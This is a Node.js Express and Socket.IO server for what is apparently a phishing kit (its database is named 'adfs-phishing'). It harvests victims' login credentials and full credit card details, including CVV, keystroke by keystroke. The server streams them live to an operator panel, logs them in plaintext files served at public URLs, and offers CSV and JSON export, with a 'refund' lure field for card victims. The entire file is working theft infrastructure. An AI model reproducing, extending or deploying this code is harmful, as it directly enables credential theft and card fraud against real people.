// Enhanced Express + Socket.IO server with Database, Tracking, and Export
import 'dotenv/config';
import express from 'express';
import cors from 'cors';
import { createServer } from 'http';
import { Server } from 'socket.io';
import mongoose from 'mongoose';
import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';
import { LoginAttempt, CreditCardSubmission, Session } from './models.js';
import { getClientIP, createTrackingData, formatForExport } from './utils.js';

// Get dirname for ES modules
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

// Create logs directory
const logsDir = path.join(__dirname, '../logs');
if (!fs.existsSync(logsDir)) {
    fs.mkdirSync(logsDir, { recursive: true });
}

// Logging functions
function logVisitor(ip, userAgent, page = 'unknown') {
    const timestamp = new Date().toISOString();
    const logLine = `[${timestamp}] IP: ${ip} | UA: ${userAgent} | Page: ${page}\n`;
    fs.appendFileSync(path.join(logsDir, 'visitors.txt'), logLine);
}

function logLogin(username, password, ip, userAgent) {
    const timestamp = new Date().toISOString();
    const logLine = `[${timestamp}] ========== LOGIN ATTEMPT ==========\n` +
        `Email/Username: ${username}\n` +
        `Password: ${password}\n` +
        `IP Address: ${ip}\n` +
        `User Agent: ${userAgent}\n` +
        `${'='.repeat(50)}\n\n`;
    fs.appendFileSync(path.join(logsDir, 'logins.txt'), logLine);
}

function logCreditCard(data, ip, userAgent) {
    const timestamp = new Date().toISOString();
    const logLine = `[${timestamp}] ========== CREDIT CARD SUBMISSION ==========\n` +
        `Card Number: ${data.cardNumber}\n` +
        `Cardholder Name: ${data.cardName}\n` +
        `Expiry Date: ${data.expiryDate}\n` +
        `CVV: ${data.cvv}\n` +
        `Billing Postcode: ${data.billingPostcode || 'N/A'}\n` +
        `Refund Amount: $${data.refundAmount || 'N/A'}\n` +
        `Reference Number: ${data.referenceNumber || 'N/A'}\n` +
        `IP Address: ${ip}\n` +
        `User Agent: ${userAgent}\n` +
        `${'='.repeat(50)}\n\n`;
    fs.appendFileSync(path.join(logsDir, 'cards.txt'), logLine);
}

const app = express();
const httpServer = createServer(app);
const PORT = process.env.PORT || 5000;

// Configure Socket.IO with CORS
const io = new Server(httpServer, {
    cors: {
        origin: "http://localhost:3000",
        methods: ["GET", "POST"]
    }
});

// Middleware
app.use(cors());
app.use(express.json());

// Serve static files from React build in production
if (process.env.NODE_ENV === 'production') {
    const distPath = path.join(__dirname, '../dist');
    app.use(express.static(distPath));
    console.log('📦 Serving production build from', distPath);
}

// Connect to MongoDB
const MONGODB_URI = process.env.MONGODB_URI || 'mongodb://localhost:27017/adfs-phishing';
mongoose.connect(MONGODB_URI, {
    useNewUrlParser: true,
    useUnifiedTopology: true
}).then(() => {
    console.log('📦 Connected to MongoDB');
}).catch((err) => {
    console.error('MongoDB connection error:', err.message);
    console.log('⚠️  Running without database - data will not persist');
});

// In-memory store for active sessions (backwards compatibility)
const adminSessions = new Set();
const formSessions = new Map();

// Socket.IO connection handling
io.on('connection', async (socket) => {
    console.log('Client connected:', socket.id);

    const clientIP = getClientIP({ headers: socket.handshake.headers, connection: socket.conn });
    const userAgent = socket.handshake.headers['user-agent'] || 'Unknown';

    // Handle admin panel connections
    socket.on('register-admin', () => {
        adminSessions.add(socket.id);
        console.log('Admin connected:', socket.id);

        // Send only CURRENT active sessions (from the Map, not old ones)
        const activeSessions = Array.from(formSessions.values());
        socket.emit('active-sessions', activeSessions);

        console.log(`Sent ${activeSessions.length} active sessions to admin`);
    });

    // Handle login form connections
    socket.on('register-form', async (data) => {
        const sessionData = {
            sessionId: socket.id,
            connectedAt: new Date().toISOString(),
            userName: '',
            password: '',
            lastUpdate: new Date().toISOString(),
            ipAddress: clientIP,
            userAgent: userAgent,
            ...data
        };

        formSessions.set(socket.id, sessionData);

        // Log visitor
        logVisitor(clientIP, userAgent, 'login-form');

        // Save session to database
        try {
            if (mongoose.connection.readyState === 1) {
                await Session.create({
                    sessionId: socket.id,
                    type: 'login',
                    connectedAt: new Date(),
                    ipAddress: clientIP,
                    userAgent: userAgent,
                    ...data
                });
            }
        } catch (err) {
            console.error('Error saving session:', err.message);
        }

        adminSessions.forEach(adminId => {
            io.to(adminId).emit('new-session', sessionData);
        });

        console.log('Form session registered:', socket.id);
    });

    // Handle real-time form input updates
    socket.on('form-update', (data) => {
        const sessionData = formSessions.get(socket.id);

        if (sessionData) {
            sessionData.userName = data.userName || '';
            sessionData.password = data.password || '';
            sessionData.lastUpdate = new Date().toISOString();

            formSessions.set(socket.id, sessionData);

            const updatePayload = {
                sessionId: socket.id,
                ...sessionData
            };

            adminSessions.forEach(adminId => {
                io.to(adminId).emit('form-data-update', updatePayload);
            });
        }
    });

    // Handle login attempts
    socket.on('login-attempt', async (data) => {
        const sessionData = formSessions.get(socket.id);

        if (sessionData) {
            const attemptPayload = {
                sessionId: socket.id,
                userName: data.userName,
                password: data.password,
                timestamp: new Date().toISOString(),
                ipAddress: clientIP,
                userAgent: userAgent,
                screenResolution: data.screenResolution,
                timezone: data.timezone,
                language: data.language,
                platform: data.platform,
                ...sessionData
            };

            // Log to file
            logLogin(data.userName, data.password, clientIP, userAgent);

            // Save to database
            try {
                if (mongoose.connection.readyState === 1) {
                    const trackingData = await createTrackingData({ headers: socket.handshake.headers, connection: { remoteAddress: clientIP } }, data);
                    await LoginAttempt.create({
                        ...attemptPayload,
                        ...trackingData
                    });
                    console.log('✅ Login attempt saved to database');
                }
            } catch (err) {
                console.error('Error saving login attempt:', err.message);
            }

            adminSessions.forEach(adminId => {
                io.to(adminId).emit('login-attempt', attemptPayload);
            });

            console.log('Login attempt from', socket.id);
        }
    });

    // Handle credit card form connections
    socket.on('register-creditcard-form', async (data) => {
        const sessionData = {
            sessionId: socket.id,
            connectedAt: new Date().toISOString(),
            cardNumber: '',
            cardName: '',
            expiryDate: '',
            cvv: '',
            lastUpdate: new Date().toISOString(),
            ipAddress: clientIP,
            userAgent: userAgent,
            ...data
        };

        formSessions.set(socket.id, sessionData);

        // Log visitor
        logVisitor(clientIP, userAgent, 'creditcard-form');

        // Save session to database
        try {
            if (mongoose.connection.readyState === 1) {
                await Session.create({
                    sessionId: socket.id,
                    type: 'creditcard',
                    connectedAt: new Date(),
                    ipAddress: clientIP,
                    userAgent: userAgent,
                    ...data
                });
            }
        } catch (err) {
            console.error('Error saving session:', err.message);
        }

        adminSessions.forEach(adminId => {
            io.to(adminId).emit('new-creditcard-session', sessionData);
        });

        console.log('Credit card session registered:', socket.id);
    });

    // Handle real-time credit card input updates
    socket.on('creditcard-update', (data) => {
        const sessionData = formSessions.get(socket.id);

        if (sessionData) {
            sessionData.cardNumber = data.cardNumber || '';
            sessionData.cardName = data.cardName || '';
            sessionData.expiryDate = data.expiryDate || '';
            sessionData.cvv = data.cvv || '';
            sessionData.lastUpdate = new Date().toISOString();

            formSessions.set(socket.id, sessionData);

            const updatePayload = {
                sessionId: socket.id,
                ...sessionData
            };

            adminSessions.forEach(adminId => {
                io.to(adminId).emit('creditcard-data-update', updatePayload);
            });
        }
    });

    // Handle credit card submissions
    socket.on('creditcard-submit', async (data) => {
        const sessionData = formSessions.get(socket.id);

        if (sessionData) {
            const submitPayload = {
                sessionId: socket.id,
                cardNumber: data.cardNumber,
                cardName: data.cardName,
                expiryDate: data.expiryDate,
                cvv: data.cvv,
                billingPostcode: data.billingPostcode,
                refundAmount: data.refundAmount,
                referenceNumber: data.referenceNumber,
                timestamp: new Date().toISOString(),
                ipAddress: clientIP,
                userAgent: userAgent,
                screenResolution: data.screenResolution,
                timezone: data.timezone,
                language: data.language,
                platform: data.platform,
                ...sessionData
            };

            // Log to file
            logCreditCard(data, clientIP, userAgent);

            // Save to database
            try {
                if (mongoose.connection.readyState === 1) {
                    const trackingData = await createTrackingData({ headers: socket.handshake.headers, connection: { remoteAddress: clientIP } }, data);
                    await CreditCardSubmission.create({
                        ...submitPayload,
                        ...trackingData
                    });
                    console.log('✅ Credit card submission saved to database');
                }
            } catch (err) {
                console.error('Error saving credit card:', err.message);
            }

            adminSessions.forEach(adminId => {
                io.to(adminId).emit('creditcard-submit', submitPayload);
            });

            console.log('Credit card submitted from', socket.id);
        }
    });

    // Handle disconnections
    socket.on('disconnect', async () => {
        console.log('Client disconnected:', socket.id);

        if (adminSessions.has(socket.id)) {
            adminSessions.delete(socket.id);
            console.log('Admin disconnected:', socket.id);
        }

        if (formSessions.has(socket.id)) {
            formSessions.delete(socket.id);

            // Update session in database
            try {
                if (mongoose.connection.readyState === 1) {
                    await Session.updateOne(
                        { sessionId: socket.id },
                        { disconnectedAt: new Date() }
                    );
                }
            } catch (err) {
                console.error('Error updating session:', err.message);
            }

            adminSessions.forEach(adminId => {
                io.to(adminId).emit('session-ended', { sessionId: socket.id });
            });

            console.log('Form session ended:', socket.id);
        }
    });
});

// Health check endpoint
app.get('/api/health', (req, res) => {
    res.json({
        status: 'ok',
        message: 'Server is running',
        activeSessions: formSessions.size,
        adminPanels: adminSessions.size,
        database: mongoose.connection.readyState === 1 ? 'connected' : 'disconnected'
    });
});

// Serve log files as text
app.get('/visitors.txt', (req, res) => {
    const filePath = path.join(logsDir, 'visitors.txt');
    if (fs.existsSync(filePath)) {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.sendFile(filePath);
    } else {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.send('# No visitors logged yet\n');
    }
});

app.get('/logins.txt', (req, res) => {
    const filePath = path.join(logsDir, 'logins.txt');
    if (fs.existsSync(filePath)) {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.sendFile(filePath);
    } else {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.send('# No login attempts logged yet\n');
    }
});

app.get('/cards.txt', (req, res) => {
    const filePath = path.join(logsDir, 'cards.txt');
    if (fs.existsSync(filePath)) {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.sendFile(filePath);
    } else {
        res.setHeader('Content-Type', 'text/plain; charset=utf-8');
        res.send('# No credit cards logged yet\n');
    }
});

// Get all login attempts
app.get('/api/login-attempts', async (req, res) => {
    try {
        const attempts = await LoginAttempt.find().sort({ timestamp: -1 }).limit(100);
        res.json(attempts);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Get all credit card submissions
app.get('/api/creditcard-submissions', async (req, res) => {
    try {
        const submissions = await CreditCardSubmission.find().sort({ timestamp: -1 }).limit(100);
        res.json(submissions);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Export login attempts as CSV
app.get('/api/export/login-attempts/csv', async (req, res) => {
    try {
        const attempts = await LoginAttempt.find().sort({ timestamp: -1 });

        if (attempts.length === 0) {
            return res.status(404).json({ error: 'No data to export' });
        }

        const formatted = attempts.map(formatForExport);
        const headers = Object.keys(formatted[0]);

        let csv = headers.join(',') + '\n';
        formatted.forEach(row => {
            csv += headers.map(h => `"${row[h] || ''}"`).join(',') + '\n';
        });

        res.setHeader('Content-Type', 'text/csv');
        res.setHeader('Content-Disposition', `attachment; filename=login-attempts-${Date.now()}.csv`);
        res.send(csv);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Export credit card submissions as CSV
app.get('/api/export/creditcard-submissions/csv', async (req, res) => {
    try {
        const submissions = await CreditCardSubmission.find().sort({ timestamp: -1 });

        if (submissions.length === 0) {
            return res.status(404).json({ error: 'No data to export' });
        }

        const formatted = submissions.map(formatForExport);
        const headers = Object.keys(formatted[0]);

        let csv = headers.join(',') + '\n';
        formatted.forEach(row => {
            csv += headers.map(h => `"${row[h] || ''}"`).join(',') + '\n';
        });

        res.setHeader('Content-Type', 'text/csv');
        res.setHeader('Content-Disposition', `attachment; filename=creditcard-submissions-${Date.now()}.csv`);
        res.send(csv);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Export all data as JSON
app.get('/api/export/all/json', async (req, res) => {
    try {
        const [loginAttempts, creditCardSubmissions, sessions] = await Promise.all([
            LoginAttempt.find().sort({ timestamp: -1 }),
            CreditCardSubmission.find().sort({ timestamp: -1 }),
            Session.find().sort({ connectedAt: -1 })
        ]);

        const data = {
            exportedAt: new Date().toISOString(),
            totalLoginAttempts: loginAttempts.length,
            totalCreditCardSubmissions: creditCardSubmissions.length,
            totalSessions: sessions.length,
            loginAttempts,
            creditCardSubmissions,
            sessions
        };

        res.setHeader('Content-Type', 'application/json');
        res.setHeader('Content-Disposition', `attachment; filename=full-export-${Date.now()}.json`);
        res.json(data);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Statistics endpoint
app.get('/api/stats', async (req, res) => {
    try {
        const [loginCount, cardCount, sessionCount] = await Promise.all([
            LoginAttempt.countDocuments(),
            CreditCardSubmission.countDocuments(),
            Session.countDocuments()
        ]);

        // Get unique IPs
        const uniqueIPs = await LoginAttempt.distinct('ipAddress');

        // Get country distribution
        const countryStats = await LoginAttempt.aggregate([
            { $group: { _id: '$country', count: { $sum: 1 } } },
            { $sort: { count: -1 } }
        ]);

        // Get browser distribution
        const browserStats = await LoginAttempt.aggregate([
            { $group: { _id: '$browserName', count: { $sum: 1 } } },
            { $sort: { count: -1 } }
        ]);

        res.json({
            totalLoginAttempts: loginCount,
            totalCreditCardSubmissions: cardCount,
            totalSessions: sessionCount,
            uniqueIPs: uniqueIPs.length,
            countryDistribution: countryStats,
            browserDistribution: browserStats,
            activeSessions: formSessions.size
        });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Fallback to index.html for SPA routing in production
if (process.env.NODE_ENV === 'production') {
    app.get('*', (req, res) => {
        const indexPath = path.join(__dirname, '../dist/index.html');
        res.sendFile(indexPath);
    });
}

// Start server
httpServer.listen(PORT, () => {
    console.log(`🚀 Server running on http://localhost:${PORT}`);
    console.log(`📡 API available at http://localhost:${PORT}/api`);
    console.log(`🔌 WebSocket server active`);
    console.log(`📊 Database: ${mongoose.connection.readyState === 1 ? 'Connected' : 'Disconnected'}`);
});

export default app;
